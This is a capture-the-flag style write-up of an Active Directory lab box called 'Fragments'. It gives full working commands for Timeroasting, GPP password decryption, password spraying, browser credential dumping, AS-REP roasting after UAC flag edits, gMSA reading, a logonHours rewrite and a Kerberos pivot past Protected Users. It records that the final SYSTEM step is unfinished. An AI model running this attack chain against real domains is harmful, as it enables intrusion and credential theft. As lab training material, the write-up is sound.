---
title: "Fragments"
description: "NFS recon → Timeroasting → GPP password → UAC-attribute abuse (AS-REP) → gMSA read → logonHours rewrite → Protected Users bypass with Shadow Creds."
date: 2026-11-25
platform: "Windows"
category_label: "Active Directory"
difficulty: "Insane"
lab: "HackSmarter"
tags: [active-directory, timeroasting, gpp, as-rep-roasting, gmsa, bloodyad, protected-users, shadow-credentials]
---

## Executive Summary

- Exposed **NFS** `/incidents` export → IR-log clues → **Timeroasting** the `FRG0310$` machine account → crack with Hashcat.
- Machine account → `gpp_password` decrypts a `Groups.xml` secret → spray to `c.white` (in `REMOTEMGMT`) → Evil-WinRM + `user.txt`.
- Opera GX saved data (`hack-browser-data`) → internal password-vault JSON → `j.woods` and `d.goggins` (time-restricted).
- `j.woods` has `userAccountControl: WRITE` over `o.rodrigo` → add `DONT_REQ_PREAUTH`, clear `ACCOUNTDISABLE` → AS-REP roast + crack Olivia.
- Olivia `ReadGMSAPassword` over `PROD$` → `PROD$` has `logonHours: WRITE` on `d.goggins` → lift the time restriction → `d.goggins` → `ADMINACCS` → `GenericAll` on `shareadmin`.
- `shareadmin` is in **Protected Users** (NTLM blocked) → pivot to Kerberos (`-k`) via Shadow Creds → add `c.white` to `IIS_IUSRS` (`SeImpersonatePrivilege`). **Final SYSTEM step still in progress — see status note.**

## Setup

A single in-scope host — the Domain Controller — reached over VPN with no credentials. Objective: initial access, then lateral movement and privesc to full domain compromise.

![Fragments lab objective]({{ '/assets/img/fragments/01-setup.png' | relative_url }})
*One host in scope (`DC01`, 10.0.27.48); get in, then work up to the whole domain. (The lab's internal IP shifts between resets — later screenshots show `10.1.4.64`.)*

## Enumeration

A full Nmap against `DC01.fragments.local` — alongside the usual DC ports, **NFS** (111 / 2049) is exposed.

<details markdown="1">
<summary>Full Nmap scan — DC01</summary>

```text
# Nmap 7.99 scan initiated Wed Nov 25 01:15:10 2026 as: nmap -vvv -p 53,88,111,135,139,389,445,464,593,636,2049,3268,3269,3389,5985,9389,... -4 -Pn -sCV -A -oN nmap-fragments.txt 10.0.27.48
Nmap scan report for DC01.fragments.local (10.0.27.48)
Host is up, received user-set (0.25s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-25 06:15:17Z)
111/tcp   open  rpcbind       2-4 (RPC #100000)
|   100003  2,3,4       2049/tcp   nfs
|   100005  1,2,3       2049/tcp   mountd
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: fragments.local)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
2049/tcp  open  nlockmgr      1-4 (RPC #100021)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: fragments.local)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server
| rdp-ntlm-info:
|   NetBIOS_Computer_Name: DC01
|   DNS_Computer_Name: DC01.fragments.local
|   Product_Version: 10.0.26100
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
9389/tcp  open  mc-nmf        .NET Message Framing

Host script results:
| smb2-security-mode:
|   3.1.1: Message signing enabled and required
```
</details>

NFS (port 2049) is open — enumerate the exports with `showmount`.

```bash
showmount -e 10.0.27.48
```

![showmount -e → /incidents]({{ '/assets/img/fragments/02-showmount.png' | relative_url }})

There's an `/incidents` export. Create a mount point and mount it.

```bash
mkdir /tmp/mnt
sudo mount -t nfs 10.0.27.48:/incidents /tmp/mnt
```

> Note: I hit a mount timeout, so I **reset the machine** and it worked.

![mounting /incidents]({{ '/assets/img/fragments/03-mount.png' | relative_url }})

Two files in the mounted directory.

![ls /tmp/mnt — two IR logs]({{ '/assets/img/fragments/04-incident-files.png' | relative_url }})

These are incident-response logs:

<details markdown="1">
<summary>IR_20260122_ACC.log</summary>

A user account attribute was accidentally modified, breaking the account — hinting at a misconfiguration such as a missing pre-auth requirement or a plaintext password in a description field.

![IR_20260122_ACC.log]({{ '/assets/img/fragments/05-ir-acc-log.png' | relative_url }})
</details>

<details markdown="1">
<summary>IR_20260202_FRG0310.log</summary>

A Windows Defender detection on workstation `FRG0310` (a machine account): unusual PowerShell execution, credential-caching anomalies, and repeated failed auth from a user session.

![IR_20260202_FRG0310.log]({{ '/assets/img/fragments/06-ir-frg-log.png' | relative_url }})
</details>

Enumerating SMB — build a hosts file:

```bash
nxc smb 10.0.27.48 --generate-hosts-file host-fragments
```

![nxc generate-hosts-file]({{ '/assets/img/fragments/07-gen-hosts.png' | relative_url }})

No credentials were provided, so test for null and guest login.

![null works, guest disabled]({{ '/assets/img/fragments/08-null-guest.png' | relative_url }})

Null login works and the guest account is disabled. Null can authenticate but can't enumerate shares.

![null can't enumerate shares — STATUS_ACCESS_DENIED]({{ '/assets/img/fragments/09-null-shares.png' | relative_url }})

The IR logs also referenced a machine account, `FRG0310$`. Trying its name as a password is a dead end:

![FRG0310 / FRG0310$ password guess fails]({{ '/assets/img/fragments/10-frg-account.png' | relative_url }})

A UDP scan to check for SNMP or anything else interesting:

![UDP scan — 123/udp open]({{ '/assets/img/fragments/11-udp-scan.png' | relative_url }})

Port `123/UDP` is open → **Timeroasting**.

<div class="callout" markdown="1">
**Timeroasting** abuses Microsoft's authenticated NTP extension (MS-SNTP): an unauthenticated attacker can obtain a crackable hash derived from a **computer account** password and crack it offline.
</div>

```bash
nxc smb 10.0.27.48 -u '' -p '' -M timeroast
```

![nxc -M timeroast]({{ '/assets/img/fragments/12-timeroast.png' | relative_url }})

Crack the timeroast hash with Hashcat (mode `31300`, MS-SNTP).

```bash
hashcat.exe -a 0 -m 31300 timeroasting-frag.txt rockyou.txt --username
```

![hashcat starting]({{ '/assets/img/fragments/13-hashcat.png' | relative_url }})

![hashcat recovers the FRG0310$ password]({{ '/assets/img/fragments/14-hashcat-cracked.png' | relative_url }})

The cracked password works for the `FRG0310$` machine account.

```bash
nxc smb 10.0.27.48 -u 'FRG0310$' -p '[redacted]'
```

![FRG0310$ auth success]({{ '/assets/img/fragments/15-frg-auth.png' | relative_url }})

Enumerating shares gives only default read on `IPC$`, `NETLOGON` and `SYSVOL`.

## Access as `c.white`

I habitually run NetExec's `gpp_password` — it searches SYSVOL for Group Policy Preferences passwords and decrypts them. This time it hit.

```bash
nxc smb 10.0.27.48 -u 'FRG0310$' -p '[redacted]' -M gpp_password
```

![gpp_password finds Groups.xml]({{ '/assets/img/fragments/17-gpp.png' | relative_url }})

Using `impacket-smbclient` to read the `Groups.xml` from SYSVOL confirms a stored credential (`FRG-Admin`).

![Groups.xml with decryptable password]({{ '/assets/img/fragments/18-groups-xml.png' | relative_url }})

Build a user list with NetExec…

```bash
nxc smb 10.0.27.48 -u 'FRG0310$' -p '[redacted]' --users
```

![domain user list]({{ '/assets/img/fragments/19-users.png' | relative_url }})

…and spray the GPP password across all users.

```bash
nxc smb 10.0.27.48 -u users.txt -p '[redacted]' --smb-timeout 30
```

![spray hit — c.white]({{ '/assets/img/fragments/20-spray-cwhite.png' | relative_url }})

The password belongs to `c.white`. Enumerate shares as that user:

![c.white shares]({{ '/assets/img/fragments/21-cwhite-shares.png' | relative_url }})

Collect BloodHound as `c.white`:

```bash
bloodhound-python -c All -d fragments.local -u c.white -p '[redacted]' -dc dc01.fragments.local -ns 10.0.27.48 --zip
```

![bloodhound-python collection]({{ '/assets/img/fragments/22-bh-collect.png' | relative_url }})

`c.white` has no outbound object control but is a member of `REMOTEMGMT`…

![c.white in REMOTEMGMT]({{ '/assets/img/fragments/23-remotemgmt.png' | relative_url }})

…so we get remote access with `evil-winrm`.

```bash
evil-winrm -i 10.0.27.48 -u c.white -p '[redacted]'
```

![Evil-WinRM as c.white]({{ '/assets/img/fragments/24-winrm-cwhite.png' | relative_url }})

`user.txt` is on `c.white`'s Desktop.

![tree showing user.txt]({{ '/assets/img/fragments/25-user-tree.png' | relative_url }})

![user.txt]({{ '/assets/img/fragments/26-user-flag.png' | relative_url }})

## Harvesting browser creds → `j.woods` / `d.goggins`

Enumerating for privesc / lateral movement, I checked `Program Files`:

![ls Program Files]({{ '/assets/img/fragments/27-progfiles.png' | relative_url }})

![ls Program Files (x86)]({{ '/assets/img/fragments/28-progfiles-x86.png' | relative_url }})

Going through the profile I found an **Opera GX Stable** directory — likely saved logins.

![Opera GX Stable directory]({{ '/assets/img/fragments/29-operagx-dir.png' | relative_url }})

A bit of research on tools to extract browser data:

![recommended extraction tools]({{ '/assets/img/fragments/30-tool-research.png' | relative_url }})

Uploaded the `hack-browser-data` binary:

![upload hack-browser-data.exe]({{ '/assets/img/fragments/31-upload-hbd.png' | relative_url }})

And dumped the saved data:

```bash
.\hack-browser-data.exe dump -b 'opera-gx' -p 'C:\Users\c.white\appdata\roaming\Opera GX Stable' -d C:\Users\c.white\Desktop\output
```

![hack-browser-data dump]({{ '/assets/img/fragments/32-hbd-dump.png' | relative_url }})

The output includes `bookmark.json`, `extension.json`, `localstorage.json`, and `sessionstorage.json`.

![output JSON files]({{ '/assets/img/fragments/33-output-files.png' | relative_url }})

`bookmark.json` holds a "My Vault" bookmark pointing at an internal `passwordmgmt.fragments.local` URL with a Base64 `vaultData` parameter.

![bookmark.json with Base64 vaultData]({{ '/assets/img/fragments/34-bookmark.png' | relative_url }})

Decoding the Base64 reveals an internal "password vault" JSON with two users, `j.woods` and `d.goggins` (passwords redacted below):

<details markdown="1">
<summary>Decoded vault JSON (passwords redacted)</summary>

```json
{
  "company": "Fragments Inc.",
  "domain": "fragments.local",
  "description": "Internal corporate password vault - CONFIDENTIAL",
  "passwords": [
    {
      "id": "FRG-EMP-0421",
      "username": "j.woods",
      "display_name": "Jordan Woods",
      "title": "Senior Network Architect",
      "password": "[redacted]"
    },
    {
      "id": "FRG-EMP-1877",
      "username": "d.goggins",
      "display_name": "David DG. Goggins",
      "title": "Security Operations Lead",
      "password": "[redacted]"
    }
  ],
  "policy_references": {
    "minimum_length": 12,
    "complexity_required": true,
    "expiration_days": 90,
    "lockout_threshold": 5
  }
}
```
</details>

Enumerate SMB with the two new users. Nothing new in shares for `j.woods`:

![j.woods SMB — nothing new]({{ '/assets/img/fragments/35-jwoods-smb.png' | relative_url }})

`d.goggins` fails with `STATUS_INVALID_LOGON_HOURS`:

![d.goggins STATUS_INVALID_LOGON_HOURS]({{ '/assets/img/fragments/36-goggins-hours.png' | relative_url }})

<div class="callout" markdown="1">
`STATUS_INVALID_LOGON_HOURS` means the username/password are correct, but the account is outside its allowed **Logon Hours** window, so AD rejects authentication.
</div>

BloodHound for `j.woods` shows no obvious escalation path:

![j.woods — no BloodHound path]({{ '/assets/img/fragments/37-jwoods-bh.png' | relative_url }})

## UAC attribute abuse → AS-REP roast Olivia

<div class="callout" markdown="1">
When BloodHound shows no path, pivot to **bloodyAD** — it dumps raw, granular write permissions straight from the ACL (e.g. attribute-level `userAccountControl` / `logonHours` writes) that BloodHound's pre-defined edges can miss.
</div>

`bloodyAD ... get writable` shows `j.woods` has `WRITE` over Olivia Rodrigo. The `--detail` view shows exactly `userAccountControl: WRITE`:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'j.woods' -p '[redacted]' get writable --detail
```

![bloodyAD get writable --detail — userAccountControl WRITE over o.rodrigo]({{ '/assets/img/fragments/39-bloodyad-detail.png' | relative_url }})

Tie this back to `IR_20260122_ACC.log` ("I may have messed up one of the account attributes"). The admin likely broke Olivia's `userAccountControl`. With write access, add `DONT_REQ_PREAUTH` to make her AS-REP-roastable:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'j.woods' -p '[redacted]' add uac o.rodrigo -f DONT_REQ_PREAUTH
```

![add DONT_REQ_PREAUTH]({{ '/assets/img/fragments/40-add-preauth.png' | relative_url }})

AS-REP roast with `impacket-GetNPUsers`:

```bash
impacket-GetNPUsers fragments.local/o.rodrigo -dc-ip 10.0.27.48 -no-pass
```

It errors with `KDC_ERR_CLIENT_REVOKED` — the account is also disabled.

![GetNPUsers — KDC_ERR_CLIENT_REVOKED]({{ '/assets/img/fragments/41-asrep-revoked.png' | relative_url }})

Check Olivia's UAC flags:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'j.woods' -p '[redacted]' get object 'o.rodrigo' --attr userAccountControl
```

![o.rodrigo UAC — ACCOUNTDISABLE set]({{ '/assets/img/fragments/42-uac-attr.png' | relative_url }})

`ACCOUNTDISABLE` is set, so clear it:

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'j.woods' -p '[redacted]' remove uac o.rodrigo -f ACCOUNTDISABLE
```

![remove ACCOUNTDISABLE]({{ '/assets/img/fragments/43-remove-disable.png' | relative_url }})

Re-run `GetNPUsers` and we get the AS-REP hash:

![GetNPUsers — AS-REP hash]({{ '/assets/img/fragments/44-asrep-hash.png' | relative_url }})

Crack it with John:

![John cracks o.rodrigo]({{ '/assets/img/fragments/45-john-olivia.png' | relative_url }})

## gMSA → logonHours rewrite → `d.goggins`

BloodHound shows Olivia has `ReadGMSAPassword` over `PROD$`:

![BloodHound — o.rodrigo ReadGMSAPassword over PROD$]({{ '/assets/img/fragments/46-bh-gmsa.png' | relative_url }})

Read the gMSA password with NetExec's `--gmsa`:

```bash
nxc ldap dc01.fragments.local -u o.rodrigo -p '[redacted]' --gmsa
```

![nxc --gmsa — PROD$ NTLM]({{ '/assets/img/fragments/47-gmsa-dump.png' | relative_url }})

`PROD$` itself has no interesting BloodHound edges:

![PROD$ — no interesting control]({{ '/assets/img/fragments/48-prod-bh.png' | relative_url }})

But its raw writable ACL (`bloodyAD ... get writable --detail`) includes `logonHours: WRITE` on `d.goggins`:

<details markdown="1">
<summary>PROD$ writable ACL (trimmed)</summary>

```text
distinguishedName: CN=Olivia OR. Rodrigo,CN=Users,DC=fragments,DC=local
userAccountControl: WRITE

distinguishedName: CN=PROD,CN=Managed Service Accounts,DC=fragments,DC=local
msDS-AllowedToActOnBehalfOfOtherIdentity: WRITE
msDS-HostServiceAccount: WRITE
... (many attribute writes)

distinguishedName: CN=David DG. Goggins,CN=Users,DC=fragments,DC=local
logonHours: WRITE
```
</details>

<div class="callout" markdown="1">
**`logonHours`** is a 21-byte binary array (168 bits) in UTC; a `1` bit permits authentication in that hour. Setting all 21 bytes to `0xFF` removes the time restriction. `bloodyAD` needs `--b64` to transmit the binary value (`////////////////////////////` is Base64 for 21 bytes of `0xFF`).
</div>

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'PROD$' -p '[redacted]' \
  set object 'd.goggins' logonHours -v '////////////////////////////' --b64
```

![set d.goggins logonHours]({{ '/assets/img/fragments/49-set-logonhours.png' | relative_url }})

`d.goggins` now authenticates:

![d.goggins auth works]({{ '/assets/img/fragments/50-goggins-auth.png' | relative_url }})

`d.goggins` has outbound control (`AddSelf`) over `ADMINACCS`:

![d.goggins → ADMINACCS]({{ '/assets/img/fragments/51-goggins-adminaccs.png' | relative_url }})

```bash
bloodyAD --host dc01.fragments.local -d fragments.local -u 'd.goggins' -p '[redacted]' add groupMember 'ADMINACCS' 'd.goggins'
```

![add d.goggins to ADMINACCS]({{ '/assets/img/fragments/52-add-adminaccs.png' | relative_url }})

`ADMINACCS` members have `GenericAll` over `shareadmin`:

![ADMINACCS GenericAll shareadmin]({{ '/assets/img/fragments/53-adminaccs-genericall.png' | relative_url }})

`GenericAll` allows Targeted Kerberoasting and ForceChangePassword:

- **Targeted Kerberoasting** — got a TGS hash but couldn't crack it:

  ```bash
  python /opt/targetedKerberoast/targetedKerberoast.py -d fragments.local -u d.goggins -p '[redacted]' -v
  ```

  ![targeted kerberoast]({{ '/assets/img/fragments/54-targetedkerb.png' | relative_url }})

- **ForceChangePassword** — set a new password on `shareadmin`:

  ```bash
  bloodyAD --host dc01.fragments.local -d fragments.local -u 'd.goggins' -p '[redacted]' set password SHAREDADMIN '[redacted]'
  ```

  ![ForceChangePassword on shareadmin]({{ '/assets/img/fragments/55-forcechangepw.png' | relative_url }})

`shareadmin` has ~50 outbound object controls:

![shareadmin — 50 outbound controls]({{ '/assets/img/fragments/56-sharedadmin-outbound.png' | relative_url }})

The most interesting is `IIS_IUSRS` — that group holds `SeImpersonatePrivilege` by default:

![GenericAll over IIS_IUSRS]({{ '/assets/img/fragments/57-iis-iusrs.png' | relative_url }})

## Protected Users bypass (Shadow Credentials)

Adding `c.white` to `IIS_IUSRS` failed via both `bloodyAD` (CredSSP / default creds) and `net rpc` (NTLM) — each returned `NT_STATUS_ACCOUNT_RESTRICTION`. BloodHound shows `shareadmin` is in **Protected Users**.

![shareadmin in Protected Users]({{ '/assets/img/fragments/60-protected-users.png' | relative_url }})

<div class="callout" markdown="1">
The **Protected Users** group blocks NTLM, CredSSP/default credentials, unconstrained/constrained delegation, and DES/RC4 Kerberos. That's why both the `net rpc` (NTLM) and password-based `bloodyAD` attempts failed. The fix is to authenticate with **Kerberos**.
</div>

Get a Kerberos TGT for `shareadmin` and cache it, then act with `-k`:

```bash
impacket-getTGT 'fragments.local/sharedadmin:[redacted]'
export KRB5CCNAME=sharedadmin.ccache
bloodyAD --host dc01.fragments.local -d fragments.local -k add groupMember 'IIS_IUSRS' 'c.white'
```

![bloodyAD -k adds c.white to IIS_IUSRS]({{ '/assets/img/fragments/62-k-add-member.png' | relative_url }})

`c.white` now holds `SeImpersonatePrivilege`:

![c.white whoami /priv — SeImpersonatePrivilege]({{ '/assets/img/fragments/63-seimpersonate.png' | relative_url }})

The planned potato step was caught by Defender (the binary wouldn't even run):

![SigmaPotato / sc.exe blocked by Defender]({{ '/assets/img/fragments/64-sigmapotato-blocked.png' | relative_url }})

> **Status: in progress.** This box isn't finished — the final `SeImpersonate` → SYSTEM step needs an AV-evasion pass. I'll update the writeup once it's rooted.

## Takeaways

- Exposed NFS exports are an easy unauthenticated recon win, and IR-log "clues" in labs usually map to a real misconfig.
- `bloodyAD`'s `get writable --detail` surfaces granular, attribute-level ACLs (`userAccountControl`, `logonHours`) that BloodHound's pre-defined edges miss.
- Protected Users blocks NTLM — pivot to Kerberos (`-k`) rather than fighting it.
